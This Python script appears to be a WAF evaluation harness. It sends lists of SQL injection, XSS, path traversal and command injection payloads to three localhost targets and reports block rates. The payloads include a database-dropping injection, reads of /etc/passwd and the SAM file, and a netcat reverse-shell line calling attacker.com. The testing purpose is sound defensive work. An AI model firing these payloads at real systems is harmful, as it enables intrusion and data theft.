"""
Automated attack testing script for WAF evaluation.
Tests three targets: Unprotected, ModSecurity WAF, and Custom WAF
"""
import httpx
import json
import csv
import sys
from typing import Dict, List, Tuple
from datetime import datetime
from pathlib import Path


class WAFTester:
    """Tests WAF effectiveness against various attack payloads."""
    
    # Attack payloads
    SQLI_PAYLOADS = [
        "' OR '1'='1",
        "1 UNION SELECT * FROM users",
        "1; DROP TABLE users;--",
        "' OR 1=1 --",
        "admin' OR 1=1#",
        "' OR 'a'='a",
        "1' AND SLEEP(5)--",
        "1' AND BENCHMARK(10000000, MD5('a'))--",
        "1' OR (1=1)--",
        "' OR 'x'='x' OR 'y'='y",
    ]
    
    XSS_PAYLOADS = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src='javascript:alert(1)'>",
        "<marquee onstart=alert(1)>",
        "';alert(1);//",
        "<img src=x onerror='alert(String.fromCharCode(88,83,83))'>",
        "<div onmouseover='alert(1)'>",
    ]
    
    PATH_TRAVERSAL_PAYLOADS = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "....//....//....//etc/passwd",
        "%2e%2e%2fetc%2fpasswd",
        "..%252f..%252fetc%252fpasswd",
    ]
    
    CMD_INJECTION_PAYLOADS = [
        "; cat /etc/passwd",
        "| whoami",
        "& ipconfig",
        "&& netstat -an",
        "|| id",
        "; nc -e /bin/bash attacker.com 4444",
    ]
    
    NORMAL_PAYLOADS = [
        "python",
        "search term",
        "user@example.com",
        "12345",
        "hello world",
    ]
    
    def __init__(self):
        """Initialize tester."""
        self.client = httpx.Client(timeout=10, verify=False)
        self.results: Dict[str, Dict] = {
            "unprotected": {},
            "modsecurity": {},
            "custom_waf": {},
        }
    
    def test_target(
        self,
        target_name: str,
        target_url: str,
    ) -> Dict[str, any]:
        """
        Test a target against all payloads.
        
        Returns dict with results.
        """
        print(f"\n{'='*60}")
        print(f"Testing: {target_name} ({target_url})")
        print(f"{'='*60}")
        
        results = {
            "target": target_name,
            "url": target_url,
            "total_payloads": 0,
            "blocked": 0,
            "allowed": 0,
            "errors": 0,
            "payloads_by_type": {},
            "response_times": [],
        }
        
        payload_types = {
            "SQL Injection": self.SQLI_PAYLOADS,
            "XSS": self.XSS_PAYLOADS,
            "Path Traversal": self.PATH_TRAVERSAL_PAYLOADS,
            "Command Injection": self.CMD_INJECTION_PAYLOADS,
            "Normal": self.NORMAL_PAYLOADS,
        }
        
        for payload_type, payloads in payload_types.items():
            results["payloads_by_type"][payload_type] = {
                "total": 0,
                "blocked": 0,
                "allowed": 0,
            }
            
            for payload in payloads:
                results["total_payloads"] += 1
                results["payloads_by_type"][payload_type]["total"] += 1
                
                # Test via query parameter
                status_code, response_time = self._test_payload(
                    target_url, payload
                )
                
                results["response_times"].append(response_time)
                
                # Determine if blocked or allowed
                if status_code == 403:
                    results["blocked"] += 1
                    results["payloads_by_type"][payload_type]["blocked"] += 1
                    status = "BLOCKED ✓"
                elif 200 <= status_code < 300:
                    results["allowed"] += 1
                    results["payloads_by_type"][payload_type]["allowed"] += 1
                    status = "ALLOWED ✗"
                else:
                    results["errors"] += 1
                    status = f"ERROR ({status_code})"
                
                print(
                    f"  [{payload_type:20}] {status:15} "
                    f"Payload: {payload[:40]:<40}"
                )
        
        # Calculate block rate
        results["block_rate"] = (
            round(results["blocked"] / results["total_payloads"] * 100, 2)
            if results["total_payloads"] > 0
            else 0
        )
        
        # Calculate average response time
        results["avg_response_time"] = (
            round(sum(results["response_times"]) / len(results["response_times"]), 3)
            if results["response_times"]
            else 0
        )
        
        print(f"\nResults for {target_name}:")
        print(f"  Total Payloads: {results['total_payloads']}")
        print(f"  Blocked: {results['blocked']}")
        print(f"  Allowed: {results['allowed']}")
        print(f"  Errors: {results['errors']}")
        print(f"  Block Rate: {results['block_rate']}%")
        print(f"  Avg Response Time: {results['avg_response_time']}ms")
        
        return results
    
    def _test_payload(self, target_url: str, payload: str) -> Tuple[int, float]:
        """
        Test a single payload against target.
        
        Returns (status_code, response_time_ms)
        """
        try:
            start_time = datetime.now()
            response = self.client.get(
                target_url,
                params={"id": payload},
            )
            end_time = datetime.now()
            
            response_time = (end_time - start_time).total_seconds() * 1000
            return response.status_code, response_time
        
        except Exception as e:
            print(f"  Error testing payload: {e}")
            return 0, 0
    
    def run_all_tests(self) -> None:
        """Run tests against all targets."""
        targets = [
            ("Unprotected App", "http://localhost:3000/vulnerabilities/sqli/"),
            ("ModSecurity WAF", "http://localhost:8081/vulnerabilities/sqli/"),
            ("Custom WAF", "http://localhost:8082/vulnerabilities/sqli/"),
        ]
        
        all_results = []
        
        for target_name, target_url in targets:
            try:
                result = self.test_target(target_name, target_url)
                all_results.append(result)
                self.results[target_name.lower().replace(" ", "_")] = result
            except Exception as e:
                print(f"Error testing {target_name}: {e}")
        
        # Save results
        self._save_results(all_results)
    
    def _save_results(self, results: List[Dict]) -> None:
        """Save results to JSON and CSV files."""
        results_dir = Path("testing/results")
        results_dir.mkdir(parents=True, exist_ok=True)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        # Save JSON
        json_file = results_dir / f"results_{timestamp}.json"
        with open(json_file, "w") as f:
            json.dump(results, f, indent=2)
        print(f"\nResults saved to: {json_file}")
        
        # Save CSV summary
        csv_file = results_dir / f"results_{timestamp}.csv"
        with open(csv_file, "w", newline="") as f:
            writer = csv.writer(f)
            writer.writerow([
                "Target",
                "Total Payloads",
                "Blocked",
                "Allowed",
                "Errors",
                "Block Rate (%)",
                "Avg Response Time (ms)"
            ])
            for result in results:
                writer.writerow([
                    result["target"],
                    result["total_payloads"],
                    result["blocked"],
                    result["allowed"],
                    result["errors"],
                    result["block_rate"],
                    result["avg_response_time"],
                ])
        print(f"CSV saved to: {csv_file}")
        
        # Save markdown summary
        md_file = results_dir / f"results_{timestamp}.md"
        self._save_markdown_summary(md_file, results)
        print(f"Markdown summary saved to: {md_file}")
    
    def _save_markdown_summary(self, filepath: Path, results: List[Dict]) -> None:
        """Save markdown summary of results."""
        with open(filepath, "w") as f:
            f.write("# WAF Testing Results\n\n")
            f.write(f"**Test Date**: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
            
            # Summary table
            f.write("## Summary Table\n\n")
            f.write("| Target | Total | Blocked | Allowed | Block Rate | Avg Response Time |\n")
            f.write("|--------|-------|---------|---------|------------|-------------------|\n")
            for result in results:
                f.write(
                    f"| {result['target']} | "
                    f"{result['total_payloads']} | "
                    f"{result['blocked']} | "
                    f"{result['allowed']} | "
                    f"{result['block_rate']}% | "
                    f"{result['avg_response_time']}ms |\n"
                )
            
            f.write("\n## Detailed Results\n\n")
            for result in results:
                f.write(f"### {result['target']}\n\n")
                f.write(f"- **URL**: {result['url']}\n")
                f.write(f"- **Total Payloads**: {result['total_payloads']}\n")
                f.write(f"- **Blocked**: {result['blocked']}\n")
                f.write(f"- **Allowed**: {result['allowed']}\n")
                f.write(f"- **Errors**: {result['errors']}\n")
                f.write(f"- **Block Rate**: {result['block_rate']}%\n")
                f.write(f"- **Avg Response Time**: {result['avg_response_time']}ms\n\n")
                
                # Payload breakdown
                f.write("#### Payload Type Breakdown\n\n")
                for ptype, stats in result['payloads_by_type'].items():
                    f.write(
                        f"- **{ptype}**: {stats['total']} total, "
                        f"{stats['blocked']} blocked, {stats['allowed']} allowed\n"
                    )
                f.write("\n")


def main():
    """Main entry point."""
    print("\n" + "="*60)
    print("WAF AUTOMATED TESTING FRAMEWORK")
    print("="*60)
    print("Testing: SQL Injection, XSS, Path Traversal, Command Injection")
    print("Targets: Unprotected App, ModSecurity WAF, Custom WAF")
    
    tester = WAFTester()
    
    try:
        tester.run_all_tests()
        print("\n" + "="*60)
        print("Testing Complete!")
        print("="*60)
    except KeyboardInterrupt:
        print("\nTesting interrupted by user.")
        sys.exit(1)
    except Exception as e:
        print(f"Error during testing: {e}")
        sys.exit(1)


if __name__ == "__main__":
    main()
